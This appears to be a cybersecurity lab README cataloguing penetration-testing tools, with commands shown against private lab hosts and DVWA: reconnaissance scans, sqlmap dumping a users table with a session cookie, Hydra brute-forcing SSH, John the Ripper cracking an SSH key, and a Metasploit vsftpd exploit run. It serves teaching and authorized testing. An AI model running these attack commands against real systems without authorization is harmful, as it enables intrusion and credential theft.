
# Information Gathering
## Amass
It is an open-source tool used for network mapping and information gathering.

Used For:
* Subdomain Enumeration.
* Network Mapping.
* Attack Surface Discovery.
* Vulnerability Assessment.
* Threat Intelligence Integration.
* Penetration Testing.
* Bug Bounty Hunting.
* Security Research.
* Incident Response.

`amass enum -d google.com -log debug.txt -v`

amass: This is the command-line tool for Amass.

enum: This is the Amass subcommand used for enumerating subdomains.

-d google.com: Specifies the target domain for which you want to enumerate subdomains. In this case, it's set to google.com.

-log debug.txt: This parameter instructs Amass to log debugging information to a file named debug.txt. The debug log will contain detailed information about Amass's activities, which can be useful for troubleshooting if any issues arise.

-v: This flag stands for "verbose." When used, it makes Amass output more detailed information during its execution. It provides additional insights into the process, which can be helpful for understanding what Amass is doing at each step.

![Screenshot 2023-12-31 120206](https://github.com/gobi098/Cyber-Lab/assets/43345588/8738b3d1-4633-45a9-a63d-f0c2c851486d)

![Screenshot 2023-12-31 120225](https://github.com/gobi098/Cyber-Lab/assets/43345588/ec1165ae-05ed-4705-9e95-e9427828a2f3)

![Screenshot 2023-12-31 120500](https://github.com/gobi098/Cyber-Lab/assets/43345588/f69b4f63-0c2b-4bcd-950b-bb3492cdefea)


***

## NetDiscover

It is a simple tool that allows us to discover active hosts on our network. It works by sending ARP requests and then listening for the responses to identify live hosts.

`sudo netdiscover`

![Screenshot 2023-12-31 184544](https://github.com/gobi098/Cyber-Lab/assets/43345588/f074ec12-1893-47b9-a308-c45ba3bc1da9)

***

## Nmap

nmap (Network Mapper) is a open-source tool for network discovery and security auditing. It's commonly used for port scanning, service version detection, and vulnerability assessment.

`nmap -oN scan_results.txt 192.168.117.244`

![Screenshot 2023-12-31 185349](https://github.com/gobi098/Cyber-Lab/assets/43345588/cba1a59c-934f-44e1-b0fc-947db42e4951)

***

# Vulnerability Analysis 

## Nikto 

Nikto is a open-source web server scanner that helps identify potential security vulnerabilities on web servers. 

Nikto is  designed to perform tests on web servers to discover common issues and misconfigurations that could be exploited by attackers.

Nikto also checks for server configuration items such as the presence of multiple index files, HTTP server options, and will attempt to identify installed web servers and software.

`nikto -h http://192.168.232.11/ -o niktoresult.txt`

![Screenshot 2024-01-02 183315](https://github.com/gobi098/Cyber-Lab/assets/43345588/6550a57b-a9e3-42be-9265-6646edd2c613)

***

## Legion

Legion tool is a semi-automated network penetration testing framework. Legion is very easy to operate. 

It has the feature of real-time auto-saving of project results and tasks.

Automatic detection of  CVEs (Common Vulnerabilities and Exposures)

We have installed a vulnerable Virtual machine to test the Legion tool.

![Screenshot 2023-12-31 221047](https://github.com/gobi098/Cyber-Lab/assets/43345588/3260af10-8f0b-47f9-8f59-abc8564f323f)

![Screenshot 2023-12-31 221059](https://github.com/gobi098/Cyber-Lab/assets/43345588/4e8ef2ab-b34b-4333-993e-a8cf412c6325)

***


## NSE(NMap Scripting Engine)

Nmap Scripting Engine (NSE) is a feature of Nmap that allows us to write and execute scripts to automate a variety of tasks during the scanning process.
 
Nmap scripts are written in the Lua programming language and are used for tasks such as service version detection, vulnerability detection, and more.

![Screenshot 2023-12-31 222409](https://github.com/gobi098/Cyber-Lab/assets/43345588/d1127089-dea1-4457-8543-bff37e614905)

![Screenshot 2023-12-31 222421](https://github.com/gobi098/Cyber-Lab/assets/43345588/7726e7e3-92cc-45dc-9ec9-f7ce327395f0)

`sudo nmap -sC`
>  Nmap will conduct a scan that includes the default script scan on the specified target(s). This can be a quick way to gather additional information about the target, including service version detection and potential vulnerabilities.

![Screenshot 2023-12-31 222452](https://github.com/gobi098/Cyber-Lab/assets/43345588/ae8b3bda-d17b-4ca1-9331-65c5f22a38b9)

***

# Web Application Analysis

## Burp Suite

Burp Suite is a cybersecurity tool used for web application security testing. 

It provides various features for assessing the security of web applications, including scanning for vulnerabilities, manipulating and analyzing web traffic.

![Screenshot 2023-12-31 224457](https://github.com/gobi098/Cyber-Lab/assets/43345588/9a151dd0-8226-4a98-b896-e6ecdaa27788)

![Screenshot 2023-12-31 224250](https://github.com/gobi098/Cyber-Lab/assets/43345588/b37b7779-a75c-41b5-b8b1-81bc5c25d39b)

***

## SKIPFISH

Skipfish is a open-source Automated Penetration Testing tool.  

Skipfish is used for information gathering and testing the security of websites and web servers. 

Skipfish tool functions and makes a map on the console of the targeted site using recursive crawl and dictionary-based probes. 

Skipfish tool gives us all the security checks that are active in the domain. 

`skipfish -o SkipfishTEST http://192.168.232.11/`

![Screenshot 2024-01-01 101228](https://github.com/gobi098/Cyber-Lab/assets/43345588/20a3c767-eb42-4e44-87da-608a16aff63e)

![Screenshot 2024-01-01 101311](https://github.com/gobi098/Cyber-Lab/assets/43345588/a90381bb-6619-456d-ad84-2c4de2f0e494)


***

## Dirb

Dirb is an online directory scanner that searches web servers for hidden files, directories, and pages.

Dirb may be used to detect typical web server folders and files, such as admin pages, backup files, and configuration files. 

It operates by sending [HTTP ]queries to the server and analyzing the answers to identify the existence of a file or directory.

`dirb http://192.168.232.11/ -o result.txt`

![Screenshot 2024-01-01 094453](https://github.com/gobi098/Cyber-Lab/assets/43345588/ed478cc4-bc56-4b6a-99cc-3afe2e39648a)

![Screenshot 2024-01-01 094528](https://github.com/gobi098/Cyber-Lab/assets/43345588/1f0e7115-d517-4952-a60a-ce064d68a53f)

***

# Database Assessment

## SQLMAP

sqlmap is a powerful open-source penetration testing tool that automates the process of identifying and exploiting SQL injection vulnerabilities in web applications. 
> SQL injection is a common and severe security vulnerability that occurs when an attacker is able to insert or manipulate SQL queries in a way that allows unauthorized access to the underlying database.

`sqlmap -h`

![Screenshot 2024-01-01 122113](https://github.com/gobi098/Cyber-Lab/assets/43345588/f7b2ffa5-77b0-44a0-93c9-acd6ef9f3cbf)

`sqlmap -u "http://192.168.232.11/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low"`

![Screenshot 2024-01-01 122146](https://github.com/gobi098/Cyber-Lab/assets/43345588/9a9b6198-c76b-4812-addc-6a4960234509)

`sqlmap -u "http://192.168.232.11/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" --dbs`

![Screenshot 2024-01-01 122250](https://github.com/gobi098/Cyber-Lab/assets/43345588/deda18bc-f056-41e7-9ae5-759f734db625)

`sqlmap -u "http://192.168.232.11/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" -D dvwa --tables`

![Screenshot 2024-01-01 123001](https://github.com/gobi098/Cyber-Lab/assets/43345588/fe52df4f-f1c9-4f19-8dab-cebe0ea2553e)

`sqlmap -u "http://192.168.232.11/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" -D dvwa -t users --columns`

![Screenshot 2024-01-01 122418](https://github.com/gobi098/Cyber-Lab/assets/43345588/ab6b43ca-c46b-47db-a261-1452f5a1e632)

`sqlmap -u "http://192.168.232.11/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" -D dvwa -t users --dump`

![Screenshot 2024-01-01 122341](https://github.com/gobi098/Cyber-Lab/assets/43345588/68daf1bb-5373-4ba3-9922-04945bf405a5)


***

# Password Attacks

## Hashcat

Hashcat is a open-source password recovery tool that uses brute-force and dictionary attacks to crack password hashes. 

Hashcat supports a wide range of hashing algorithms and can utilize the computing power of GPUs for faster cracking. 

Hashcat is often employed for security audits and penetration testing to assess the strength of passwords and identify potential vulnerabilities in systems. 

Hashcat versatility and speed make it a valuable tool for cybersecurity professionals.

![Screenshot 2024-01-01 123753](https://github.com/gobi098/Cyber-Lab/assets/43345588/a2eaf1ee-18fb-4c4a-871e-5b93de7f276e)

![Screenshot 2024-01-01 125019](https://github.com/gobi098/Cyber-Lab/assets/43345588/ebae9eb6-554d-4705-ac90-cbc6ff238924)

***

## Hydra

Hydra is a powerful online password-cracking tool that supports various protocols for attack. 

Hydra is used to perform brute-force attacks to guess login credentials such as usernames and passwords. 

Hydra supports a wide range of protocols and services including HTTP, HTTPS, FTP, SMB, SSH, Telnet, and more.

Hydra is only applicable for commonly used password it cant be used for complicated passwords.

`hydra -l demo -P /usr/share/wordlists/rockyou.txt ssh://192.168.232.126`

![Screenshot 2024-01-02 180931](https://github.com/gobi098/Cyber-Lab/assets/43345588/9ad56725-6af9-4955-b71f-7fa522ad20c3)

***

## John The Ripper

John the Ripper is a open-source password cracking software. 

John the Ripper is designed to identify weak passwords by performing various types of attacks on password hashes. 

John the Ripper supports a variety of hash algorithms and password hash formats. 

John the Ripper doesn't need any username to crack the password, if we give the hash value it will give the password.  

`ssh2john id_rsa > hash.txt`

`john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

![Screenshot 2024-01-02 181804](https://github.com/gobi098/Cyber-Lab/assets/43345588/63eb1dc0-caca-4999-85f9-31c10279b257)

***
# Exploitation Tools

## Metasploit

Metasploit is an open source platform that supports vulnerability research, exploit development.

Metasploit provides a vast collection of exploits, payloads, and modules to identify and exploit vulnerabilities in target systems. 

Metasploit's modular architecture and community support make it a powerful tool for analyzing and securing computer systems. 

`nmap -sV 192.168.232.11`

![Screenshot 2024-01-02 205613](https://github.com/gobi098/Cyber-Lab/assets/43345588/4b05a853-e6b0-4902-b922-e5e24f825c85)

`msfconsole`

![Screenshot 2024-01-02 210152](https://github.com/gobi098/Cyber-Lab/assets/43345588/d37f9241-0f30-4972-8308-07bd8bd330f1)

`search vsftpd`

![Screenshot 2024-01-02 210203](https://github.com/gobi098/Cyber-Lab/assets/43345588/16b1a16e-c28c-4638-9f92-5180e7f20aae)

![Screenshot 2024-01-02 210220](https://github.com/gobi098/Cyber-Lab/assets/43345588/7724e84b-e85d-41b5-92bd-7e8efce5138b)

`show options`
> `set RHOSTS 192.168.232.11`

![Screenshot 2024-01-02 210341](https://github.com/gobi098/Cyber-Lab/assets/43345588/5a495eb7-0022-4e63-a629-9ddd8fdfc97d)

`exploit`

![Screenshot 2024-01-02 210351](https://github.com/gobi098/Cyber-Lab/assets/43345588/90bd889c-03aa-4271-8519-97c6229e9f9e)

***

## Searchsploit 

Searchsploit is a command-line utility within the Exploit Database (Exploit-DB) that allows users to search for and quickly locate exploit code, shellcodes, and security-related documentation. 

Searchsploit simplifies the process of finding and accessing publicly available exploits for known vulnerabilities.

`searchsploit vsftpd`

![Screenshot 2024-01-02 212731](https://github.com/gobi098/Cyber-Lab/assets/43345588/e019c4e7-092e-44cc-84b3-aa654b77ad6e)

`searchsploit -m unix/remote/49757.py`

![Screenshot 2024-01-02 212741](https://github.com/gobi098/Cyber-Lab/assets/43345588/b4636116-c72a-4a76-8be0-cb401385cf34)

***












